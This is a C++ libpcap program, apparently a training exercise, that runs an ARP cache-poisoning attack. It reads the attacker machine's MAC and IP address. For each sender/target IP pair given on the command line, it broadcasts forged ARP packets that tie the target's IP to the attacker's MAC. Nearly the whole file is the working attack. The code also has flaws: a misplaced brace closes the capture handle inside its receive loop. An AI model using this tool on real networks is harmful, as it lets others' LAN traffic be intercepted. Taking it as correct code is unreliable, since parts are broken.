#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <unistd.h>
#include <sys/ioctl.h>
#include <net/if.h>
#include <sys/socket.h>
#include <arpa/inet.h>
#include <pcap.h>
#include "ethhdr.h"
#include "arphdr.h"

#pragma pack(push, 1)
struct EthArpPacket final {
	EthHdr eth_;
	ArpHdr arp_;
};

#pragma pack(pop)


int main(int argc, char* argv[]) {
	//check the validity of the command line
	if (argc < 4 || (argc - 2) % 2 != 0) {
		return EXIT_FAILURE;
	}
	
	//check the output device
	char* dev = argv[1];
	char errbuf[PCAP_ERRBUF_SIZE];
	pcap_t* handle = pcap_open_live(dev, BUFSIZ, 1, 1, errbuf);
	if (handle == nullptr) {
		fprintf(stderr, "couldn't open device %s(%s)\n", dev, errbuf);
		return EXIT_FAILURE;
	}

	int s = socket(AF_INET, SOCK_STREAM,0);

	//// attacker mac주소
	struct ifreq ifr;

	strcpy(ifr.ifr_name, argv[1]);

	if (ioctl(s, SIOCGIFHWADDR, &ifr) < 0) {
		perror("ioctl");
		return -1;
	}
	
	unsigned char *hwaddr = reinterpret_cast<unsigned char*>(ifr.ifr_hwaddr.sa_data);

	// attacker ip주소
	if (ioctl(s, SIOCGIFADDR, &ifr) < 0) {
		perror("ioctl");
		close(s);
		return -1;
	}

	

	unsigned char *ipaddr = reinterpret_cast<unsigned char*>(ifr.ifr_addr.sa_data + 2); // Skip the address family

	close(s);
	for (int i = 2; i < argc; i += 2) {
		Ip sender_ip = Ip(argv[i]);
		Ip target_ip = Ip(argv[i + 1]);

		EthArpPacket packet;

		packet.eth_.dmac_ = Mac("ff:ff:ff:ff:ff:ff");
		packet.eth_.smac_ = Mac(hwaddr);
		packet.eth_.type_ = htons(EthHdr::Arp);
		
		packet.arp_.hrd_ = htons(ArpHdr::ETHER);
		packet.arp_.pro_ = htons(EthHdr::Ip4);
		packet.arp_.hln_ = Mac::Size;
		packet.arp_.pln_ = Ip::Size;
		packet.arp_.op_ = htons(ArpHdr::Request);
		packet.arp_.smac_ = Mac(hwaddr);
		packet.arp_.sip_ = target_ip;
		packet.arp_.tmac_ = Mac(packet.arp_.smac_);
		packet.arp_.tip_ = sender_ip;

		int res = pcap_sendpacket(handle, reinterpret_cast<const u_char*>(&packet), sizeof(EthArpPacket));
		if (res != 0) {
			fprintf(stderr, "pcap_sendpacket return %d error=%s\n", res, pcap_geterr(handle));
		}
	}

	while (true) {
		struct pcap_pkthdr* header;
		const u_char* captured_packet;
		int res = pcap_next_ex(handle, &header, &captured_packet);
		if (res ==0) continue;
		if (res == PCAP_ERROR || res == PCAP_ERROR_BREAK) {
			printf("pcap_next_ex return %d(%s)\n", res, pcap_geterr(handle));
			break;
	}

	pcap_close(handle);
	}
}
